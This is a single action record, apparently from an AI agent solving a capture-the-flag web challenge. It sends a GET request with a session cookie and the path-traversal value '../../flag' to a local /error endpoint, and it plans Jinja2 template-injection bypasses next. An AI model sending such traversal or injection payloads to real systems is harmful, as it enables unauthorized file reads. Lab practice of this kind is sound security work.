# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试/error端点通过static目录相对路径包含flag文件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试其他static子目录或Jinja2原生语法绕过","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type=../../flag\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"测试/error端点通过static目录相对路径包含flag文件","identifier":"error_include_static_traversal","next_movements":[{"id":"ssti_dynamic_include_test","op":"doing"}]}
```

